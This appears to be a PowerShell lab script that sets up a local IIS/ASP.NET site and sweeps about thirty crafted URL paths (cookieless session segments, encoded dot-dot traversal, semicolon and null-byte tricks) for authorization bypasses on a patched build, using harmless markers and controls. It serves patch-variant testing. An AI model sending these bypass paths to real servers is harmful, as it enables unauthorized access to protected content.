# Track A candidate (LAB ONLY, own site, harmless markers): IIS/ASP.NET pipeline
# parser differential - URL authorization vs handler mapping confusion.
# Duplicate-sweep note: the known cookieless+dotdot+query shape is
# CVE-2026-105519 (fixed OOB 10 Dec 2026; Server 2025 fixed build
# 26100.34034 = runner build). This script is a PATCH-ESCAPE variant sweep
# (other cookieless letters, encodings, separators, handler types) on the
# patched build, not a claim of a new bug. Bypass = HTTP 200 + protected
# marker without credentials. Controls: public page 200+marker (positive),
# canonical protected path must NOT return marker (negative).
# Output: out\trackA-pipeline-authz.txt
$ErrorActionPreference = 'Continue'
$OutDir = Join-Path (Get-Location) 'out'; New-Item -ItemType Directory -Force $OutDir | Out-Null
$LogFile = Join-Path $OutDir 'trackA-pipeline-authz.txt'
function Log($m){ $l="[{0}] {1}" -f (Get-Date -Format 'HH:mm:ss'),$m; Write-Host $l; Add-Content $LogFile $l -Encoding utf8 }
$Secret = 'TRACKASECRET7F3A'; $Public = 'TRACKAPUBLIC9B1C'
$Root = 'C:\lab-trackA\authz-site'; $Port = 18082
function Raw-Get($path){
  try {
    $tcp = New-Object Net.Sockets.TcpClient; $tcp.Connect('127.0.0.1',$Port)
    $s = $tcp.GetStream(); $req = "GET $path HTTP/1.1`r`nHost: 127.0.0.1:$Port`r`nConnection: close`r`n`r`n"
    $b = [Text.Encoding]::ASCII.GetBytes($req); $s.Write($b,0,$b.Length)
    $buf = New-Object byte[] 65536; $ms = New-Object IO.MemoryStream
    while(($n=$s.Read($buf,0,$buf.Length)) -gt 0){ $ms.Write($buf,0,$n) }
    $tcp.Close(); $t = [Text.Encoding]::UTF8.GetString($ms.ToArray())
    $status = if($t -match '^HTTP/1\.[01] (\d+)'){$Matches[1]}else{'ERR'}
    $loc = if($t -match '(?im)^Location:\s*(.+)$'){$Matches[1].Trim()}else{''}
    return @{Status=$status; Body=$t; Location=$loc}
  } catch { return @{Status='EXC'; Body=$_.Exception.Message; Location=''} }
}
try {
  Log '=== TrackA pipeline authz differential runAllManagedModulesForAllRequests=true (patched-build variant sweep) ==='
  $cv = Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion'
  Log "OS build: $($cv.CurrentBuild).$($cv.UBR) (CVE-2026-105519 fixed Server2025 = 26100.34034)"
  $dll='C:\Windows\Microsoft.NET\Framework64\v4.0.30319\System.Web.dll'
  if(Test-Path $dll){ Log "SystemWebDllFileVersion: $((Get-Item $dll).VersionInfo.FileVersion) (NemesIIS fixed = 4.8.9366.0)" }
  $iisutil='C:\Windows\System32\inetsrv\iisutil.dll'
  if(Test-Path $iisutil){ Log "iisutil.dll FileVersion: $((Get-Item $iisutil).VersionInfo.FileVersion)" }
  $features = @('IIS-WebServerRole','IIS-WebServer','IIS-CommonHttpFeatures','IIS-StaticContent','IIS-DefaultDocument','IIS-HttpErrors','IIS-RequestFiltering','IIS-NetFxExtensibility45','IIS-ISAPIExtensions','IIS-ISAPIFilter','IIS-ASPNET45','IIS-ApplicationDevelopment','IIS-Security','IIS-URLAuthorization')
  foreach($f in $features){ try{ Enable-WindowsOptionalFeature -Online -FeatureName $f -All -NoRestart -ErrorAction Stop | Out-Null }catch{ Log "feature FAILED $f" } }
  if((Get-Service W3SVC).Status -ne 'Running'){ Start-Service W3SVC }
  Import-Module WebAdministration
  if(Get-Website -Name 'trackA-authz' -ErrorAction SilentlyContinue){ Remove-Website -Name 'trackA-authz' }
  if(Test-Path $Root){ Remove-Item $Root -Recurse -Force }
  New-Item -ItemType Directory -Force $Root,(Join-Path $Root 'protected'),(Join-Path $Root 'public') | Out-Null
  & icacls $Root /grant 'IIS_IUSRS:(OI)(CI)RX' /T | Out-Null
  # Forms auth + URL authorization deny anonymous everywhere except public/login
  Set-Content (Join-Path $Root 'web.config') @"
<?xml version="1.0"?><configuration><system.web>
<compilation debug="true" targetFramework="4.8" /><httpRuntime targetFramework="4.8" />
<authentication mode="Forms"><forms loginUrl="~/public/login.aspx" /></authentication>
<authorization><deny users="?" /></authorization>
</system.web><system.webServer><modules runAllManagedModulesForAllRequests="true" /></system.webServer></configuration>
"@ -Encoding ascii
  Set-Content (Join-Path $Root 'public\web.config') @"
<?xml version="1.0"?><configuration><system.web>
<authorization><allow users="*" /></authorization>
</system.web></configuration>
"@ -Encoding ascii
  Set-Content (Join-Path $Root 'protected\web.config') @"
<?xml version="1.0"?><configuration><system.web>
<authorization><deny users="?" /></authorization>
</system.web></configuration>
"@ -Encoding ascii
  Set-Content (Join-Path $Root 'public\login.aspx') "<%@ Page Language=`"C#`" %><% Response.Write(`"LOGIN-$Public`"); %>" -Encoding ascii
  Set-Content (Join-Path $Root 'public\page.aspx') "<%@ Page Language=`"C#`" %><% Response.Write(`"$Public path=`"+Request.Path+`" file=`"+Request.FilePath); %>" -Encoding ascii
  Set-Content (Join-Path $Root 'protected\secret.aspx') "<%@ Page Language=`"C#`" %><% Response.Write(`"$Secret path=`"+Request.Path+`" file=`"+Request.FilePath); %>" -Encoding ascii
  Set-Content (Join-Path $Root 'protected\secret.ashx') "<%@ WebHandler Language=`"C#`" Class=`"TrackASecret`" %>`nusing System.Web; public class TrackASecret : IHttpHandler { public bool IsReusable{get{return true;}} public void ProcessRequest(HttpContext c){ c.Response.Write(`"$Secret-ASHX`"); } }" -Encoding ascii
  Set-Content (Join-Path $Root 'protected\secret.txt') $Secret -Encoding ascii
  if(Get-ChildItem IIS:\AppPools | Where-Object { $_.Name -eq 'trackA-pool' }){ Remove-WebAppPool -Name 'trackA-pool' }
  New-WebAppPool -Name 'trackA-pool' | Out-Null
  Set-ItemProperty 'IIS:\AppPools\trackA-pool' -Name managedRuntimeVersion -Value 'v4.0'
  Set-ItemProperty 'IIS:\AppPools\trackA-pool' -Name managedPipelineMode -Value 'Integrated'
  Log "app pool trackA-pool exists: $([bool](Get-ChildItem IIS:\AppPools | Where-Object { $_.Name -eq 'trackA-pool' }))" 
  New-Website -Name 'trackA-authz' -Port $Port -PhysicalPath $Root -ApplicationPool 'trackA-pool' | Out-Null
  Start-Website -Name 'trackA-authz'; Start-Sleep -Seconds 3
  # controls first
  $pos = Raw-Get '/public/page.aspx'; Log "CONTROL positive /public/page.aspx -> HTTP $($pos.Status) publicMarker=$($pos.Body -match $Public)"
  $neg = Raw-Get '/protected/secret.aspx'; Log "CONTROL negative /protected/secret.aspx -> HTTP $($neg.Status) secretMarker=$($neg.Body -match $Secret) location=$($neg.Location)"
  if($pos.Body -notmatch $Public -or $neg.Body -match $Secret){ Log 'VERDICT: INCONCLUSIVE (controls failed - fix lab config before interpreting variants)'; return }
  $variants = @(
    '/(S(trackalab))/protected/secret.aspx','/(F(trackalab))/protected/secret.aspx',
    '/(X(trackalab))/protected/secret.aspx','/(A(trackalab))/protected/secret.aspx',
    '/public/../protected/secret.aspx','/public/%2e%2e/protected/secret.aspx',
    '/public/..;/protected/secret.aspx','/public/%2e%2e%3b/protected/secret.aspx',
    '/protected/../protected/secret.aspx','//protected/secret.aspx',
    '/protected//secret.aspx','/protected\secret.aspx','/protected%5csecret.aspx',
    '/protected/./secret.aspx','/protected/secret.aspx/extra',
    '/protected/secret.aspx%2fextra','/protected/secret.aspx;.html',
    '/protected/secret.aspx%00.html','/protected/secret.aspx.',
    '/protected/secret.aspx%20','/PROTECTED/SECRET.ASPX',
    '/(S(trackalab))/public/../protected/secret.aspx',
    '/(S(trackalab))/public/..?x=/protected/secret.aspx',
    '/public/(S(trackalab))/../protected/secret.aspx',
    '/(S(trackalab))/protected/secret.ashx','/public/../protected/secret.ashx',
    '/protected/secret.ashx%3f','/protected/secret.txt',
    '/(S(trackalab))/protected/secret.txt','/public/../protected/secret.txt',
    '/protected%2fsecret.aspx','/%70rotected/secret.aspx'
  )
  $bypass = 0
  foreach($p in $variants){ $r = Raw-Get $p; $hit = ($r.Body -match $Secret)
    if($hit){ $bypass++; Log "BYPASS-CANDIDATE $p -> HTTP $($r.Status) secretMarker=True location=$($r.Location)" }
    else { Log ("VARIANT {0} -> HTTP {1} secretMarker=False location={2}" -f $p,$r.Status,$r.Location) } }
  if($bypass -gt 0){ Log "VERDICT: CANDIDATE-PRIMITIVE ($bypass variant(s) returned protected marker unauthenticated - coordinator verify, check duplicate vs CVE-2026-105519 shape first)" }
  else { Log 'VERDICT: NO-PRIMITIVE (all variants denied/redirected on patched build; controls valid)' }
} catch { Log "EXCEPTION: $($_.Exception.Message)"; Log 'VERDICT: BLOCKED' }
